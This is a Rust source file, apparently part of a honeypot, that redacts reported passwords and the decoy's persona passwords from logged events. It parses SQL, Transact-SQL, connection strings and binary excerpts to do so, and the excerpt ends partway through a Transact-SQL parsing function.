//! **Only bytes that a credential event of the same session reports are cut, and nothing
//! else is.** A password that could not be reported (a line cut short, a value that is not
//! base64, a statement past a limit) stays in the events as it was sent: it is evidence, and
//! cutting it would lose it. The rule holds by construction: every function here that cuts a
//! password takes [`Reported`] (or a type built from credential events) as its input, and
//! [`Reported`] is filled by the emitter from the credential events themselves
//! (`Emitter::event`), never from a guess. A password is cut where it was read: the rest of
//! a statement, a header or a line stays readable.
//!
//! * [`Written`]: the passwords a SQL statement writes, cut from the statement and from texts
//!   taken from it (targets, file names, object names).
//! * [`Presented`]: the passwords one HTTP request presented, cut from its other fields, and
//!   [`url_passwords`], those of its URLs.
//! * [`auth_lines`] and [`Held`]: the authentication lines of a line protocol, cut from
//!   anomaly excerpts.
//!
//! One rule is older and apart: the decoy's own persona passwords (the ones it accepts) are
//! cut from every event, wherever they appear (`Emitter::with_redactor`), and
//! [`cut_chars`], [`cut_bytes`], [`cut_hex`] and [`trim_cut`] keep a length limit from
//! leaving the start of one.

use std::borrow::Cow;
use std::collections::{HashMap, HashSet, VecDeque};
use std::ops::Range;

use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD};
use parking_lot::{Mutex, RwLock};
use rsh_base::{CapturedCredential, CapturedSecret};
use rsh_core::event::SecretField;
use rsh_proto_mysql::secrets::{self, Found, Reports, Secret};
use rsh_proto_mysql::sqltok::{Dialect, Token, TokenKind, tokenize};
use serde_json::Value;

use super::auth::REDACTED;

/// Most reported passwords one session remembers.
const MAX_REPORTED: usize = 1024;

/// Most persona passwords remembered for the length cuts.
const MAX_PASSWORDS: usize = 4096;

/// Passwords shorter than this are not looked for in raw excerpts: they would match by chance.
const MIN_HEX_PASSWORD: usize = 4;

/// The persona passwords of this process. Only used to decide where a length limit may fall
/// and what an excerpt may end with.
static PASSWORDS: RwLock<Vec<Box<[u8]>>> = RwLock::new(Vec::new());

/// Remembers a persona password. Called by `HoneyAuth::from_persona`.
pub(crate) fn register(password: &str) {
    let password = password.as_bytes();
    if password.len() < 2 {
        return;
    }
    let mut all = PASSWORDS.write();
    // As it is, and as Windows protocols send it: an excerpt may show either in hexadecimal.
    for form in [password.to_vec(), utf16le(password)] {
        if all.len() < MAX_PASSWORDS && !all.iter().any(|p| p.as_ref() == form.as_slice()) {
            all.push(form.into());
        }
    }
}

/// `password` in UTF-16LE (as it is, when it is not UTF-8).
fn utf16le(password: &[u8]) -> Vec<u8> {
    std::str::from_utf8(password).map_or_else(
        |_| password.to_vec(),
        |p| p.encode_utf16().flat_map(u16::to_le_bytes).collect(),
    )
}

// ---------------------------------------------------------------------------------------------
// What credential events report
// ---------------------------------------------------------------------------------------------

/// The passwords the credential events of one session report: the only ones that are cut out
/// of its other events. Each is counted, so that an event that is dropped before it is
/// published takes back only its own. Past [`MAX_REPORTED`], the one reported longest ago is
/// forgotten.
#[derive(Debug, Default)]
pub struct Reported(Mutex<VecDeque<Entry>>);

#[derive(Debug)]
struct Entry {
    secret: Box<[u8]>,
    /// Credential events built that report it.
    events: u32,
    /// Engine credentials queued and not yet built into their event.
    queued: u32,
}

/// The bytes of a secret that other events could repeat.
fn secret_bytes(secret: &CapturedSecret) -> Option<&[u8]> {
    let bytes = match secret {
        CapturedSecret::Plaintext { password } => password.as_bytes(),
        CapturedSecret::PlaintextBytes { password } => password,
        CapturedSecret::Hash { value, .. } => value.as_bytes(),
        CapturedSecret::ChallengeResponse { response, .. } => response,
        _ => return None,
    };
    (!bytes.is_empty()).then_some(bytes)
}

/// The secret `event` reports, when it is a credential event that holds one in clear.
pub(crate) fn reported_by(event: &rsh_core::Event) -> Option<&CapturedSecret> {
    match &event.rshoney.credential.as_ref()?.secret {
        Some(SecretField::Clear { value }) => Some(value),
        _ => None,
    }
}

impl Reported {
    /// A credential event of the session reports `secret`.
    pub(crate) fn note(&self, secret: &CapturedSecret) {
        self.count(secret, |e| {
            e.queued = e.queued.saturating_sub(1);
            e.events = e.events.saturating_add(1);
        });
    }

    /// An engine queued a credential that reports `secret`. Its event, when it is built, is
    /// noted by [`Reported::note`]: the two count once.
    #[cfg_attr(
        not(any(feature = "svc-postgres", feature = "svc-mysql")),
        allow(dead_code)
    )]
    pub(crate) fn note_queued(&self, secret: &CapturedSecret) {
        self.count(secret, |e| e.queued = e.queued.saturating_add(1));
    }

    fn count(&self, secret: &CapturedSecret, add: impl FnOnce(&mut Entry)) {
        let Some(bytes) = secret_bytes(secret) else {
            return;
        };
        let mut all = self.0.lock();
        let known = all.iter().position(|e| e.secret.as_ref() == bytes);
        let mut entry = match known.and_then(|i| all.remove(i)) {
            Some(entry) => entry,
            None => {
                if all.len() >= MAX_REPORTED {
                    all.pop_front();
                }
                Entry {
                    secret: bytes.into(),
                    events: 0,
                    queued: 0,
                }
            }
        };
        add(&mut entry);
        all.push_back(entry);
    }

    /// Whether a credential event of the session reports `secret`.
    pub fn holds(&self, secret: &CapturedSecret) -> bool {
        secret_bytes(secret).is_some_and(|b| self.reports(b))
    }

    /// The credential event that reported `secret` was dropped. `true` when nothing reports
    /// it any more.
    pub(crate) fn withdraw(&self, secret: &CapturedSecret) -> bool {
        let Some(bytes) = secret_bytes(secret) else {
            return false;
        };
        let mut all = self.0.lock();
        let Some(i) = all.iter().position(|e| e.secret.as_ref() == bytes) else {
            return true;
        };
        let Some(entry) = all.get_mut(i) else {
            return true;
        };
        entry.events = entry.events.saturating_sub(1);
        if entry.events == 0 && entry.queued == 0 {
            all.remove(i);
            return true;
        }
        false
    }
}

/// Shortest password looked for anywhere in bytes of unknown layout: a shorter one would cut
/// bytes that have nothing to do with it.
const ANYWHERE: usize = 4;

impl Reported {
    /// `raw` with every reported password of [`ANYWHERE`] bytes or more cut, as it is or in
    /// UTF-16LE: for bytes whose layout is not known (the excerpt of a binary protocol).
    pub fn cut_anywhere<'a>(&self, raw: &'a [u8]) -> Cow<'a, [u8]> {
        let mut out = Cow::Borrowed(raw);
        for entry in self.0.lock().iter().filter(|e| e.secret.len() >= ANYWHERE) {
            let password = &entry.secret;
            for form in [password.to_vec(), utf16le(password)] {
                if out.windows(form.len()).any(|w| w == form.as_slice()) {
                    out = Cow::Owned(replace(&out, &form, REDACTED.as_bytes()));
                }
            }
        }
        out
    }
}

/// Marks an event that still holds a password no credential event of the session reports
/// (one past what a request reports, or dropped by a full queue): how many there are
/// (`passwords_not_reported`; `passwords_uncounted` when there were more than are counted),
/// and that reading it takes the right to read credentials (`access`). Every text of `extra`
/// is looked at, and `statement` when the event carries one elsewhere; `read` reads a text
/// of the event's dialect.
#[cfg_attr(
    not(any(feature = "svc-postgres", feature = "svc-mysql", feature = "svc-tds")),
    allow(dead_code)
)]
pub(crate) fn mark_left_in(
    extra: &mut serde_json::Map<String, Value>,
    statement: &str,
    read: impl Fn(&[u8]) -> Written,
    reported: &Reported,
) {
    fn texts<'v>(value: &'v Value, out: &mut Vec<&'v str>) {
        match value {
            Value::String(s) => out.push(s),
            Value::Array(a) => a.iter().for_each(|v| texts(v, out)),
            Value::Object(o) => o.values().for_each(|v| texts(v, out)),
            _ => {}
        }
    }
    let mut all = vec![statement];
    extra.values().for_each(|v| texts(v, &mut all));
    let mut left: HashSet<Vec<u8>> = HashSet::new();
    let mut more = false;
    for text in all {
        let written = read(text.as_bytes());
        more |= written.holds_more();
        // The text may also be a connection string (a target).
        let (strings, unread) = all_connection_passwords(text.as_bytes());
        more |= unread;
        for s in written.secrets().iter().chain(&strings.secrets) {
            if s.is_written()
                && !s.value.is_empty()
                // Not what is left of a password cut before, nor the start of a
                // reported one where the text stops.
                && !is_cut_mark(&s.value)
                && !reported.reports(&s.value)
                && !(s.span.end >= text.len() && reported.begins(&s.value))
            {
                left.insert(s.value.clone());
            }
        }
    }
    // A text read as a connection string keeps the quote that closes the literal it is in:
    // that is not another password.
    let quoted: Vec<Vec<u8>> = left
        .iter()
        .filter(|v| {
            let end = v
                .iter()
                .rposition(|b| !matches!(b, b'\'' | b'"' | b')'))
                .map_or(0, |i| i.saturating_add(1));
            end < v.len() && v.get(..end).is_some_and(|bare| left.contains(bare))
        })
        .cloned()
        .collect();
    for v in quoted {
        left.remove(&v);
    }
    if !left.is_empty() {
        extra.insert("passwords_not_reported".into(), left.len().into());
    }
    if more {
        extra.insert("passwords_uncounted".into(), true.into());
    }
    if more || !left.is_empty() {
        extra.insert("access".into(), "credential".into());
    }
}

/// Whether a value read where a password stands is the mark that replaced one: whole, cut
/// short by a length limit, or with the SQL that closes the string it stood in.
#[cfg_attr(
    not(any(feature = "svc-postgres", feature = "svc-mysql", feature = "svc-tds")),
    allow(dead_code)
)]
fn is_cut_mark(value: &[u8]) -> bool {
    [secrets::REDACTED.as_bytes(), REDACTED.as_bytes()]
        .into_iter()
        .any(|mark| {
            mark.starts_with(value)
                || value.strip_prefix(mark).is_some_and(|rest| {
                    matches!(rest.first(), Some(b'\'' | b'"' | b')' | b',' | b';'))
                })
        })
}

impl Reports for Reported {
    fn reports(&self, password: &[u8]) -> bool {
        self.0.lock().iter().any(|e| e.secret.as_ref() == password)
    }

    fn begins(&self, start: &[u8]) -> bool {
        !start.is_empty() && self.0.lock().iter().any(|e| e.secret.starts_with(start))
    }
}

// ---------------------------------------------------------------------------------------------
// Length limits
// ---------------------------------------------------------------------------------------------

/// The longest prefix of `s`, at most `end` bytes long, that ends before any password which
/// runs past it.
fn safe_end(s: &[u8], mut end: usize) -> usize {
    let all = PASSWORDS.read();
    loop {
        let straddling = all.iter().filter_map(|pw| {
            let from = end.saturating_sub(pw.len().saturating_sub(1));
            (from..end.min(s.len()))
                .find(|&i| s.get(i..i.saturating_add(pw.len())) == Some(pw.as_ref()))
        });
        match straddling.min() {
            // `at` is before `end`, so this ends.
            Some(at) => end = at,
            None => return end,
        }
    }
}

/// The first `end` bytes of `s` (a character boundary), a password across the cut replaced
/// whole.
fn cut_at(s: &str, end: usize) -> String {
    let safe = safe_end(s.as_bytes(), end);
    let mut out = s.get(..safe).unwrap_or_default().to_owned();
    if safe < end {
        out.push_str(REDACTED);
    }
    out
}

/// The first `max` characters of `s`.
pub fn cut_chars(s: &str, max: usize) -> String {
    match s.char_indices().nth(max) {
        None => s.to_owned(),
        Some((end, _)) => cut_at(s, end),
    }
}

/// At most `max` bytes of `s`, at a character boundary.
pub fn cut_bytes(s: &str, max: usize) -> String {
    if s.len() <= max {
        return s.to_owned();
    }
    let mut end = max;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    cut_at(s, end)
}

/// The first `max` bytes of `b` in hexadecimal. Persona passwords are replaced before: the
/// emitter cannot see inside hexadecimal.
pub fn cut_hex(b: &[u8], max: usize) -> String {
    let longest = PASSWORDS.read().iter().map(|p| p.len()).max().unwrap_or(0);
    let window = b.get(..max.saturating_add(longest)).unwrap_or(b);
    let clean = without(window);
    hex::encode(clean.get(..max).unwrap_or(&clean))
}

/// [`cut_hex`] of `b` without `reported`: login responses that credential events of the same
/// request carry. Reading one there takes a reveal, so it is in no other event.
#[cfg_attr(not(feature = "svc-directory"), allow(dead_code))]
pub(crate) fn cut_hex_without(b: &[u8], reported: &[Vec<u8>], max: usize) -> String {
    let mut out = Cow::Borrowed(b);
    for r in reported.iter().filter(|r| !r.is_empty()) {
        if out.windows(r.len()).any(|w| w == r.as_slice()) {
            out = Cow::Owned(replace(&out, r, REDACTED.as_bytes()));
        }
    }
    cut_hex(&out, max)
}

/// `b` with every persona password of [`MIN_HEX_PASSWORD`] bytes or more replaced.
fn without(b: &[u8]) -> Cow<'_, [u8]> {
    let all = PASSWORDS.read();
    let mut out: Cow<'_, [u8]> = Cow::Borrowed(b);
    for pw in all.iter().filter(|p| p.len() >= MIN_HEX_PASSWORD) {
        if out.windows(pw.len()).any(|w| w == pw.as_ref()) {
            out = Cow::Owned(replace(&out, pw, REDACTED.as_bytes()));
        }
    }
    out
}

/// `s` with every occurrence of `needle` (not empty) replaced.
fn replace(s: &[u8], needle: &[u8], with: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(s.len());
    let mut i = 0;
    while let Some(rest) = s.get(i..).filter(|r| !r.is_empty()) {
        if !needle.is_empty() && rest.starts_with(needle) {
            out.extend_from_slice(with);
            i += needle.len();
        } else {
            out.extend(rest.first());
            i += 1;
        }
    }
    out
}

/// For `s`, which an engine cut at `limit` bytes: when it ends with the start of a persona
/// password, `s` with that start replaced. `None` when `s` was not cut or ends otherwise.
pub fn trim_cut(s: &[u8], limit: usize) -> Option<Vec<u8>> {
    // An engine cuts at a character boundary, at most three bytes short of its limit.
    if s.len().saturating_add(3) < limit {
        return None;
    }
    let all = PASSWORDS.read();
    let start = all
        .iter()
        .filter_map(|pw| {
            (1..pw.len())
                .rev()
                .find(|&n| pw.get(..n).is_some_and(|p| s.ends_with(p)))
        })
        .max()?;
    let mut out = s.get(..s.len().saturating_sub(start))?.to_vec();
    out.extend_from_slice(REDACTED.as_bytes());
    Some(out)
}

/// [`trim_cut`] on every string of `v` whose length is one of `limits` (the limits the
/// session's engine cuts at). True when something changed.
pub(crate) fn trim_cut_values(v: &mut Value, limits: &[usize]) -> bool {
    match v {
        Value::String(s) => {
            // A replaced invalid byte takes three bytes in the text it was cut from as one.
            let grown = s.matches('\u{fffd}').count().saturating_mul(2);
            let cut = limits
                .iter()
                .find(|&&l| s.len().saturating_add(3) >= l && s.len().saturating_sub(grown) <= l);
            match cut.and_then(|&l| trim_cut(s.as_bytes(), l.min(s.len()))) {
                Some(out) => {
                    *s = String::from_utf8_lossy(&out).into_owned();
                    true
                }
                None => false,
            }
        }
        // `|`, not `||`: every item is looked at.
        Value::Array(a) => a
            .iter_mut()
            .fold(false, |hit, x| trim_cut_values(x, limits) | hit),
        Value::Object(o) => o
            .values_mut()
            .fold(false, |hit, x| trim_cut_values(x, limits) | hit),
        _ => false,
    }
}

// ---------------------------------------------------------------------------------------------
// Passwords written in SQL
// ---------------------------------------------------------------------------------------------

/// Most tokens of a statement read to find the passwords it writes.
pub const SQL_TOKENS: usize = 65_536;
/// Most passwords kept for one request.
const MAX_WRITTEN: usize = 256;
/// Statements held in strings, one in the other, that are read for the variables they declare.
const MAX_VARIABLE_DEPTH: u8 = 3;
/// Most variables standing for a password that are given their value, per request.
const MAX_VARIABLES: usize = 64;
/// Most bytes of values given to such variables, past the first one.
const MAX_RESOLVED_BYTES: usize = 1 << 20;

/// Transact-SQL, as far as finding passwords needs it.
pub const TSQL: Dialect = Dialect {
    hash_comments: false,
    dash_comment_needs_space: false,
    nested_block_comments: true,
    backtick_identifiers: false,
    // With `QUOTED_IDENTIFIER OFF`, "…" holds a password as well as '…' does.
    double_quote_strings: true,
    backslash_escapes: false,
    dollar_quoting: false,
    e_strings: false,
    hex_0x: true,
    at_variables: true,
    executable_comments: false,
    compound_bodies: false,
    question_params: false,
    identifier_quote: '"',
};

/// Procedures whose arguments at these positions are passwords, with the names of those
/// arguments when they are passed by name.
const PROCEDURES: [(&str, &[usize], &[&str]); 5] = [
    ("sp_addlogin", &[1], &["@passwd"]),
    ("sp_password", &[0, 1], &["@old", "@new"]),
    ("sp_setapprole", &[1], &["@password"]),
    ("sp_addapprole", &[1], &["@password"]),
    ("sp_addlinkedsrvlogin", &[4], &["@rmtpassword"]),
];

/// Whether the argument at `position` (or named `name`) of the procedure `proc` is a password.
pub fn password_argument(proc: &str, name: &str, position: usize) -> bool {
    let proc = proc.rsplit('.').next().unwrap_or(proc);
    let proc = proc.trim_matches(['[', ']', '"']);
    PROCEDURES.iter().any(|(p, positions, names)| {
        proc.eq_ignore_ascii_case(p)
            && if name.is_empty() {
                positions.contains(&position)
            } else {
                names.iter().any(|n| name.eq_ignore_ascii_case(n))
            }
    })
}

/// The passwords a SQL statement writes.
#[derive(Clone)]
pub struct Written {
    found: Found,
    /// The literals the request writes as something else than a password.
    other: HashSet<Vec<u8>>,
    dialect: Dialect,
    transact_sql: bool,
    max_tokens: usize,
    /// Some password was read and not kept: there were more than a request keeps.
    more: bool,
}

impl Written {
    /// Reads `statement` as SQL of `dialect` (MySQL or PostgreSQL), at most `max_tokens` of it.
    pub fn in_statement(dialect: &Dialect, statement: &[u8], max_tokens: usize) -> Self {
        Self::read(*dialect, false, statement, max_tokens)
    }

    /// Reads `statement` as Transact-SQL.
    pub fn in_transact_sql(statement: &[u8], max_tokens: usize) -> Self {
        Self::read(TSQL, true, statement, max_tokens)
    }

    fn read(dialect: Dialect, transact_sql: bool, statement: &[u8], max_tokens: usize) -> Self {
        let (found, more) = find_written(statement, &dialect, transact_sql, max_tokens);
        let mut other = HashSet::new();
        // Only a text with a password, or a request that may bring one, has any use for them.
        if transact_sql || !found.is_empty() {
            other_literals(statement, &found, &dialect, max_tokens, &mut other);
        }
        Self {
            found,
            other,
            dialect,
            transact_sql,
            max_tokens,
            more,
        }
    }

    /// Reads another text of the same request (a statement passed to a procedure, the longer
    /// copy of a cut statement), and returns the variables it writes as a password.
    pub fn also_in(&mut self, statement: &[u8]) -> Vec<String> {
        let (found, more) =
            find_written(statement, &self.dialect, self.transact_sql, self.max_tokens);
        self.more |= more;
        other_literals(
            statement,
            &found,
            &self.dialect,
            self.max_tokens,
            &mut self.other,
        );
        let variables = found
            .secrets
            .iter()
            .filter_map(|s| s.variable.clone())
            .collect();
        for s in found.secrets {
            self.push(s);
        }
        variables
    }

    /// Adds a password known from its place (a procedure argument).
    pub fn add(&mut self, value: &str) {
        if !value.is_empty() {
            self.push(Secret {
                span: 0..0,
                // A place is found again in each text the password is cut from.
                at: Vec::new(),
                value: value.as_bytes().to_vec(),
                scheme: None,
                account: None,
                param: None,
                variable: None,
            });
        }
    }

    fn push(&mut self, secret: Secret) {
        let known = self.found.secrets.iter().any(|s| {
            s.value == secret.value && s.account == secret.account && s.variable == secret.variable
        });
        if known {
            return;
        }
        if self.found.secrets.len() < MAX_WRITTEN {
            self.found.secrets.push(secret);
        } else {
            self.more = true;
        }
    }

    /// Whether the request holds passwords that [`Written::secrets`] does not list, past
    /// what is kept or looked up for one request.
    pub fn holds_more(&self) -> bool {
        self.more
    }

    /// Whether `value` is exactly one of the passwords.
    pub fn is_password(&self, value: &str) -> bool {
        self.found
            .secrets
            .iter()
            .any(|s| !s.value.is_empty() && s.value == value.as_bytes())
    }

    /// The passwords, in the order they were read.
    pub fn secrets(&self) -> &[Secret] {
        &self.found.secrets
    }

    /// Gives the variables that stand for a password (`… password=@p`) their values:
    /// `lookup` returns the value of the parameter `name`. A variable without one is left
    /// out, unless its name is what was written.
    pub fn resolve_variables(&mut self, mut lookup: impl FnMut(&str) -> Option<String>) {
        // A variable is looked up once: a value can be large, and written many times.
        let mut looked_up = HashSet::new();
        let mut bytes = 0usize;
        for mut secret in std::mem::take(&mut self.found.secrets) {
            if self.found.secrets.len() >= MAX_WRITTEN {
                self.more = true;
                break;
            }
            if let Some(name) = &secret.variable {
                let key = (name.clone(), secret.account.clone());
                if looked_up.contains(&key) {
                    continue;
                }
                if looked_up.len() >= MAX_VARIABLES {
                    self.more = true;
                    continue;
                }
                looked_up.insert(key);
                match lookup(name) {
                    Some(value) => {
                        if bytes > 0 && bytes.saturating_add(value.len()) > MAX_RESOLVED_BYTES {
                            self.more = true;
                            continue;
                        }
                        bytes = bytes.saturating_add(value.len());
                        secret.value = value.into_bytes();
                        // Its place in the text is that of the name, which is no secret.
                        secret.at = Vec::new();
                        secret.variable = None;
                    }
                    None if secret.value.is_empty() => continue,
                    None => {}
                }
            }
            self.push(secret);
        }
    }

    /// [`forget_names`], for variables the request gives outside its texts (the parameters
    /// of a procedure call).
    pub fn forget_variable_names(&mut self, known: impl Fn(&str) -> bool) {
        forget_names(&mut self.found.secrets, known);
    }

    /// The statement itself (or the same text normalised or cut), with the reported
    /// passwords cut where it writes them.
    pub fn statement<'a>(&self, text: &'a str, reported: &Reported) -> Cow<'a, str> {
        if self.found.is_empty() {
            return Cow::Borrowed(text);
        }
        // Spans are positions in the statement as read: find them again in this copy.
        let (own, _) = find_written(
            text.as_bytes(),
            &self.dialect,
            self.transact_sql,
            self.max_tokens,
        );
        let cut = own.redact(text.as_bytes(), reported);
        if cut == text.as_bytes() {
            Cow::Borrowed(text)
        } else {
            Cow::Owned(String::from_utf8_lossy(&cut).into_owned())
        }
    }

    /// A text taken from the statement (a target, a file name), with the reported passwords
    /// cut where it holds them. A text that is a password whole is cut unless the request
    /// also writes it as something else: a command or a name can be the same word.
    pub fn value<'a>(&self, value: &'a str, reported: &Reported) -> Cow<'a, str> {
        if self.is_password(value)
            && !self.other.contains(value.as_bytes())
            && reported.reports(value.as_bytes())
        {
            return Cow::Borrowed(secrets::REDACTED);
        }
        let shown = self.statement(value, reported);
        // The text may also be a connection string, a URL or a command line.
        let cut = all_connection_passwords(shown.as_bytes())
            .0
            .redact(shown.as_bytes(), reported);
        if cut == shown.as_bytes() {
            shown
        } else {
            Cow::Owned(String::from_utf8_lossy(&cut).into_owned())
        }
    }
}

/// Adds the literals of `text` that are not where it writes a password to `out`.
fn other_literals(
    text: &[u8],
    found: &Found,
    dialect: &Dialect,
    max_tokens: usize,
    out: &mut HashSet<Vec<u8>>,
) {
    let mut at: Vec<&Range<usize>> = found.secrets.iter().flat_map(|s| &s.at).collect();
    at.sort_unstable_by_key(|r| r.start);
    for t in tokenize(text, dialect, max_tokens).tokens {
        if !matches!(t.kind, TokenKind::String | TokenKind::Number) {
            continue;
        }
        let next = at.partition_point(|r| r.start < t.span.start);
        if at.get(next).is_none_or(|r| r.end > t.span.end) {
            out.insert(t.value.into_bytes());
        }
    }
}

fn find_written(text: &[u8], dialect: &Dialect, tsql: bool, max_tokens: usize) -> (Found, bool) {
    let mut found = secrets::find(text, dialect, max_tokens);
    let (past, more) = past_reader_limit_in(text, dialect, max_tokens, &found);
    found.secrets.extend(past);
    if tsql {
        transact_sql(text, max_tokens, &mut found);
        if found.secrets.iter().any(|s| s.variable.is_some()) {
            let mut names = HashSet::new();
            variable_names(text, max_tokens, MAX_VARIABLE_DEPTH, &mut names);
            forget_names(&mut found.secrets, |name| names.contains(name));
        }
    }
    found.secrets.sort_by_key(|s| s.span.start);
    (found, more)
}

// ---------------------------------------------------------------------------------------------
// Connection strings past the reader's limit
// ---------------------------------------------------------------------------------------------

/// Most passwords the connection-string reader (`rsh-proto-*`) finds per key in one string.
const READER_LIMIT: usize = 64;
/// Keys in one piece of a longer string: under the reader's limit.
const PIECE: usize = 32;

/// Where the connection-string reader looks for a password in `text`: each `://`, and each
/// `password` or `pwd` key followed by `=`.
fn password_places(text: &[u8]) -> Vec<usize> {
    let mut out = Vec::new();
    for (i, three) in text.windows(3).enumerate() {
        if three == b"://" {
            out.push(i);
            continue;
        }
        let key = if text
            .get(i..i.saturating_add(8))
            .is_some_and(|k| k.eq_ignore_ascii_case(b"password"))
        {
            8
        } else if three.eq_ignore_ascii_case(b"pwd") {
            3
        } else {
            continue;
        };
        let before = i.checked_sub(1).and_then(|k| text.get(k));
        if before.is_some_and(|c| !c.is_ascii_whitespace() && !matches!(c, b';' | b'&' | b'?')) {
            continue;
        }
        let mut k = i.saturating_add(key);
        while text.get(k).is_some_and(u8::is_ascii_whitespace) {
            k = k.saturating_add(1);
        }
        if text.get(k) == Some(&b'=') {
            out.push(i);
        }
    }
    out
}

/// Every password of `text` read as a connection string or a URL, past the reader's limit per
/// string (a longer one is read in pieces), at most [`MAX_WRITTEN`]; and whether some were
/// left unread.
pub(crate) fn all_connection_passwords(text: &[u8]) -> (Found, bool) {
    let places = password_places(text);
    if places.len() <= READER_LIMIT {
        return (secrets::connection_passwords(text), false);
    }
    let mut found: Vec<Secret> = Vec::new();
    let mut from = 0;
    let ends = places.iter().copied().skip(PIECE).step_by(PIECE);
    for to in ends.chain([text.len()]) {
        for mut secret in
            secrets::connection_passwords(text.get(from..to).unwrap_or_default()).secrets
        {
            if found.len() >= MAX_WRITTEN {
                return (Found { secrets: found }, true);
            }
            let shift = |r: &mut Range<usize>| {
                *r = r.start.saturating_add(from)..r.end.saturating_add(from);
            };
            shift(&mut secret.span);
            secret.at.iter_mut().for_each(shift);
            found.push(secret);
        }
        from = to;
    }
    (Found { secrets: found }, false)
}

/// The passwords the strings of `statement` hold past the reader's limit, placed in the
/// statement (a string with escapes is cut whole), and whether some were left unread.
/// `found` is what the reader found.
fn past_reader_limit_in(
    statement: &[u8],
    dialect: &Dialect,
    max_tokens: usize,
    found: &Found,
) -> (Vec<Secret>, bool) {
    let mut out = Vec::new();
    let mut more = false;
    if password_places(statement).len() <= READER_LIMIT {
        return (out, more);
    }
    let known: HashSet<(usize, usize)> = found
        .secrets
        .iter()
        .flat_map(|s| &s.at)
        .map(|r| (r.start, r.end))
        .collect();
    let mut values: HashSet<Vec<u8>> = found.secrets.iter().map(|s| s.value.clone()).collect();
    for t in tokenize(statement, dialect, max_tokens).tokens {
        if t.kind != TokenKind::String || password_places(t.value.as_bytes()).len() <= READER_LIMIT
        {
            continue;
        }
        let (all, unread) = all_connection_passwords(t.value.as_bytes());
        more |= unread;
        let content = literal_secret(statement, &t, None)
            .at
            .first()
            .cloned()
            .unwrap_or_else(|| t.span.clone());
        let verbatim = statement.get(content.clone()) == Some(t.value.as_bytes());
        for mut secret in all.secrets {
            if verbatim {
                secret.at = secret
                    .at
                    .iter()
                    .map(|r| {
                        content.start.saturating_add(r.start)..content.start.saturating_add(r.end)
                    })
                    .collect();
                if secret.at.iter().all(|r| known.contains(&(r.start, r.end))) {
                    continue;
                }
            } else {
                if !values.insert(secret.value.clone()) {
                    continue;
                }
                secret.at = vec![content.clone()];
            }
            if out.len() >= MAX_WRITTEN {
                return (out, true);
            }
            secret.span = t.span.clone();
            out.push(secret);
        }
    }
    (out, more)
}

/// The passwords of a statement the reader of the engine does not find (past its limit per
/// string): the engine reports none of them.
#[cfg_attr(not(feature = "svc-postgres"), allow(dead_code))]
pub(crate) fn past_reader_limit(dialect: &Dialect, statement: &[u8]) -> Vec<Secret> {
    let found = secrets::find(statement, dialect, SQL_TOKENS);
    past_reader_limit_in(statement, dialect, SQL_TOKENS, &found).0
}

/// The same for a value read as a connection string (a bound parameter).
#[cfg_attr(not(feature = "svc-postgres"), allow(dead_code))]
pub(crate) fn past_reader_limit_of_value(value: &[u8]) -> Vec<Secret> {
    if password_places(value).len() <= READER_LIMIT {
        return Vec::new();
    }
    let read: HashSet<usize> = secrets::connection_passwords(value)
        .secrets
        .iter()
        .map(|s| s.span.start)
        .collect();
    all_connection_passwords(value)
        .0
        .secrets
        .into_iter()
        .filter(|s| !read.contains(&s.span.start))
        .collect()
}

/// The variables `text` declares, assigns or passes by name, in lower case, in the statements
/// it holds as strings too (`depth` of them).
fn variable_names(text: &[u8], max_tokens: usize, depth: u8, out: &mut HashSet<String>) {
    let tokens = tokenize(text, &TSQL, max_tokens).tokens;
    for (i, t) in tokens.iter().enumerate() {
        match t.kind {
            TokenKind::Variable => {
                let assigned = tokens.get(i + 1).is_some_and(|p| p.value == "=");
                let declared = i
                    .checked_sub(1)
                    .and_then(|i| tokens.get(i))
                    .is_some_and(|p| p.is_word("declare"));
                if assigned || declared {
                    out.insert(t.value.to_ascii_lowercase());
                }
            }
            TokenKind::String if t.value.contains('@') => {
                out.extend(declared(&t.value).map(str::to_ascii_lowercase));
                if depth > 0 {
                    variable_names(t.value.as_bytes(), max_tokens, depth - 1, out);
                }
            }
            _ => {}
        }
    }
}

/// A connection string that names a variable of the request (`password=@p`) holds no password
/// of its own: the name read as one is dropped.
fn forget_names(secrets: &mut [Secret], known: impl Fn(&str) -> bool) {
    for s in secrets {
        if let Some(name) = &s.variable
            && s.value.eq_ignore_ascii_case(name.as_bytes())
            && known(&name.to_ascii_lowercase())
        {
            s.value.clear();
            s.at.clear();
        }
    }
}

/// The secret a string token holds: its content is between the quotes.
fn literal_secret(statement: &[u8], at: &Token, account: Option<String>) -> Secret {
    let s = statement.get(at.span.clone()).unwrap_or_default();
    let open = s
        .iter()
        .position(|&b| b == b'\'' || b == b'"')
        .map_or(0, |p| p + 1);
    let close = usize::from(s.len() > open && matches!(s.last(), Some(b'\'' | b'"')));
    let content = at.span.start + open..at.span.end - close;
    Secret {
        span: at.span.clone(),
        at: vec![content],
        value: at.value.clone().into_bytes(),
        scheme: None,
        account,
        param: None,
        variable: None,
    }
}

/// The names declared by the second argument of `sp_executesql` (`@a int, @b nvarchar(9)`).
pub(crate) fn declared(declaration: &str) -> impl Iterator<Item = &str> {
    declaration
        .split(',')
        .filter_map(|d| d.split_whitespace().next())
        .filter(|w| w.starts_with('@'))
}

/// The forms of Transact-SQL the shared rules do not know: `SECRET = '…'`, the positional
/// password arguments of [`PROCEDURES`], `OPENROWSET('…','server';'user';'password',…)` and
/// the arguments of `sp_executesql` that stand for a password.
fn transact_sql(statement: &[u8], max_tokens: usize, found: &mut Found) {
    let tokens = tokenize(statement, &TSQL, max_tokens).tokens;
    let t = tokens.as_slice();
    // The strings already read as a password: each is taken once.
    let mut taken: HashSet<(usize, usize)> = found
        .secrets
        .iter()
        .filter(|s| s.variable.is_none())
        .map(|s| (s.span.start, s.span.end))
        .collect();
    let mut add = |secret: Secret| {
        if taken.insert((secret.span.start, secret.span.end)) {
            found.secrets.push(secret);
        }
    };
    let string = |k: usize| t.get(k).filter(|p| p.kind == TokenKind::String);
    let punct = |k: usize, c: &str| t.get(k).is_some_and(|p| p.value == c);
    for (i, tok) in t.iter().enumerate() {
        if tok.is_word("secret")
            && punct(i + 1, "=")
            && let Some(v) = string(i + 2)
        {
            add(literal_secret(statement, v, None));
        }
        // `OPENROWSET('provider', 'server';'user';'password', …)`.
        if tok.is_word("openrowset")
            && punct(i + 1, "(")
            && punct(i + 3, ",")
            && punct(i + 5, ";")
            && punct(i + 7, ";")
